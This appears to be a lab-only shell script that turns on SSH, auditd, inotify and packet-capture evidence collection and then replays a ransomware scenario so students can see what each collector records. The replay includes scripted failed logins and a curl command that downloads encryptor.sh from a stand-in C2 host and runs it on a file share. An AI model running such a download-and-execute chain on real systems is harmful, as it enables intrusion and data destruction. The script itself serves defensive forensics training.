#!/usr/bin/env bash
# evidence_lab.sh: LAB ONLY (disposable VM, run as root). Turns on four kinds of evidence collection,
# replays ExampleVet's ransomware scenario through them, and saves what each one recorded.
#   up      start collectors: sshd auth log, auditd execve rule, inotify file events, tcpdump
#   attack  replay the scenario (failed logins, contractor key login, download, encryption)
#   down    stop everything; evidence stays in ./evidence
set -euo pipefail
cd "$(dirname "$0")" || exit 1
E=$PWD/evidence; SHARE=/srv/examplevet/lab7/share; C2=198.51.100.10
case ${1:-} in
up)
  rm -rf "$E"; mkdir -p "$E" /var/log/audit
  ./setup_lab7.sh >/dev/null; chown -R extit: /srv/examplevet/lab7
  # c2: a network namespace with a documentation address, joined to this host (10.20.0.5) by a veth pair
  ip netns add c2; ip link add v-host type veth peer name v-c2 netns c2
  ip addr add 10.20.0.5/24 dev v-host; ip link set v-host up; ip route add 198.51.100.0/24 dev v-host
  ip -n c2 addr add $C2/24 dev v-c2; ip -n c2 link set v-c2 up; ip -n c2 link set lo up; ip -n c2 route add 10.20.0.0/24 dev v-c2
  ip netns exec c2 python3 -m http.server 8000 --bind $C2 --directory payload >/dev/null 2>&1 & echo $! > "$E/.pids"
  # authentication: a lab sshd on 127.0.0.1:2222, verbose log
  #   (sshd -E writes no timestamps; syslog or journald would add them, so we add them here)
  /usr/sbin/sshd -D -e -p 2222 -o ListenAddress=127.0.0.1 -o LogLevel=VERBOSE -o PasswordAuthentication=no 2>&1 |
    python3 -u -c 'import sys,datetime
for l in sys.stdin: print(datetime.datetime.now().isoformat(timespec="milliseconds"), l, end="", flush=True)' > "$E/auth.log" &
  sleep 0.5; ss -ltnpH 'sport = :2222' | grep -o 'pid=[0-9]*' | head -1 | cut -d= -f2 >> "$E/.pids"
  # process: every execve, tagged with a key
  auditd; sleep 1; auditctl -D >/dev/null; auditctl -a always,exit -F arch=b64 -S execve -k proc_exec >/dev/null
  # file: create/delete/modify events under the share
  inotifywait -m -r -q --format '%e %w%f' -e create,delete,modify,moved_to "$SHARE" |
    python3 -u -c 'import sys,datetime
for l in sys.stdin: print(datetime.datetime.now().isoformat(timespec="milliseconds"), l, end="", flush=True)' > "$E/file-events.log" & echo $! >> "$E/.pids"
  # network: packets to and from the c2 address
  tcpdump -i v-host -nn -tttt -w "$E/net.pcap" "host $C2" >/dev/null 2>&1 & echo $! >> "$E/.pids"
  sleep 1; echo "collectors up; evidence in $E" ;;
attack)
  mkdir -p .lab; key=.lab/extit_key; [[ -f $key ]] || ssh-keygen -q -t ed25519 -N '' -f "$key"
  install -d -o extit -m 700 ~extit/.ssh; install -o extit -m 600 "$key.pub" ~extit/.ssh/authorized_keys
  o=(-p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes -o LogLevel=ERROR)
  for u in admin administrator backup; do ssh "${o[@]}" "$u@127.0.0.1" true 2>/dev/null || true; sleep 0.3; done
  ssh "${o[@]}" -i "$key" extit@127.0.0.1 "curl -s -o /tmp/upd.sh http://$C2:8000/encryptor.sh && bash /tmp/upd.sh $SHARE && rm -f /tmp/upd.sh"
  sleep 1; echo "scenario replayed" ;;
down)
  auditctl -D >/dev/null 2>&1 || true; pkill -x auditd || true
  [[ -f $E/.pids ]] && xargs -r kill < "$E/.pids" 2>/dev/null; rm -f "$E/.pids"; pkill -x inotifywait || true
  sleep 1; cp /var/log/audit/audit.log "$E/audit.log" 2>/dev/null || true
  ip netns del c2 2>/dev/null || true   # also removes the veth pair
  rm -f ~extit/.ssh/authorized_keys      # remove the lab key the scenario installed
  echo "collectors stopped; evidence:"; ls -l "$E" ;;
*) echo "usage: $0 up|attack|down" >&2; exit 2 ;;
esac
